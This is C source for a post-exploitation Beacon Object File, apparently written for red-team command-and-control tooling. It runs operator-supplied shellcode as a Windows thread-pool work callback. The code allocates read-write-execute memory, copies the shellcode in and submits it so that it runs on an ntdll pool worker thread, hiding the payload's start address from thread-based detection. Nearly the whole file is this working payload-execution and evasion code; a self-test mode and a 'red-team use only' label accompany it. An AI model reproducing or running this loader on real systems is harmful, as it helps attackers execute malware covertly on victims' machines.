/* poolexec.c — ADV-5 thread-pool execution BOF (local counterpart to PoolParty).
 *
 * Executes a payload as a Windows thread-pool WORK CALLBACK using the documented
 * CreateThreadpoolWork / SubmitThreadpoolWork / WaitForThreadpoolWorkCallbacks
 * APIs. The payload therefore runs on an ntdll-owned pool worker thread whose
 * start address is ntdll!TppWorkerThread — NOT on a thread whose start address is
 * the payload buffer (as CreateThread / CreateRemoteThread would produce). That
 * start-address laundering is exactly the property the remote PoolParty variants
 * abuse; here it is done entirely in-process with documented APIs.
 *
 * Two modes:
 *   - default (no args): run an internal callback that records the pool worker
 *     thread id, proving the work ran on a different (pool) thread — a safe,
 *     self-verifying mechanism demo with no external payload.
 *   - shellcode arg (--):  VirtualAlloc RWX, copy the bytes, and submit the buffer
 *     directly as the work callback so the shellcode runs on a pool worker thread.
 *
 * This BOF does NOT implement REMOTE thread-pool injection (writing another
 * process's worker factory / TP_IO / TP_ALPC / TP_JOB / TP_DIRECT / TP_TIMER
 * queues). That relies on undocumented, version-sensitive internals and remains a
 * reference-only catalog pointer — see README.md rest-gaps.
 *
 * Windows-x64 only. AUTHORIZED RED-TEAM USE ONLY. Detection: README.md.
 */
#include "bofdefs.h"

#ifdef _WIN32

/* Sentinel (non-zero => .data, not .bss). The internal callback overwrites it
 * with its own thread id, which go() then compares against the caller's tid. */
static volatile u32 g_worker_tid = 0xFFFFFFFF;

/* Internal work callback for the self-verifying demo mode. */
static void work_cb(PTP_CALLBACK_INSTANCE inst, PVOID ctx, PTP_WORK work) {
    (void)inst; (void)ctx; (void)work;
    g_worker_tid = KERNEL32$GetCurrentThreadId();
}

static void byte_copy(u8 *dst, const u8 *src, int n) {
    for (int i = 0; i < n; i++) dst[i] = src[i];
}

void go(char *args, int len) {
    int scLen = 0;
    char *sc = 0;
    if (args && len > 0) {
        datap parser;
        BeaconDataParse(&parser, args, len);
        sc = BeaconDataExtract(&parser, &scLen);
    }

    PTP_WORK_CALLBACK cb;
    int shellcodeMode = (sc && scLen > 0);

    if (shellcodeMode) {
        /* Stage the shellcode into RWX and run it AS the work callback. */
        u8 *mem = (u8 *)KERNEL32$VirtualAlloc(0, (u64)scLen,
                                              MEM_COMMIT_RESERVE, PAGE_EXECUTE_READWRITE);
        if (!mem) {
            BeaconPrintf(CALLBACK_ERROR, "VirtualAlloc failed (err=%lu)", KERNEL32$GetLastError());
            return;
        }
        byte_copy(mem, (const u8 *)sc, scLen);
        cb = (PTP_WORK_CALLBACK)mem;
    } else {
        cb = (PTP_WORK_CALLBACK)work_cb;
    }

    PTP_WORK work = KERNEL32$CreateThreadpoolWork(cb, 0, 0);
    if (!work) {
        BeaconPrintf(CALLBACK_ERROR, "CreateThreadpoolWork failed (err=%lu)", KERNEL32$GetLastError());
        return;
    }

    DWORD caller = KERNEL32$GetCurrentThreadId();
    KERNEL32$SubmitThreadpoolWork(work);
    KERNEL32$WaitForThreadpoolWorkCallbacks(work, 0);
    KERNEL32$CloseThreadpoolWork(work);

    if (shellcodeMode) {
        BeaconPrintf(CALLBACK_OUTPUT,
            "shellcode (%d bytes) submitted + ran as a thread-pool work callback (caller tid=%lu; ran on an ntdll pool worker)",
            scLen, caller);
    } else if (g_worker_tid != 0xFFFFFFFF && g_worker_tid != caller) {
        BeaconPrintf(CALLBACK_OUTPUT,
            "thread-pool work executed on pool worker tid=%lu (caller tid=%lu) — start address is ntdll!TppWorkerThread, not the payload",
            (unsigned long)g_worker_tid, caller);
    } else {
        BeaconPrintf(CALLBACK_ERROR,
            "work callback did not run on a distinct pool thread (worker=%lu caller=%lu)",
            (unsigned long)g_worker_tid, caller);
    }
}

#else
void go(char *args, int len) { (void)args; (void)len; }
#endif
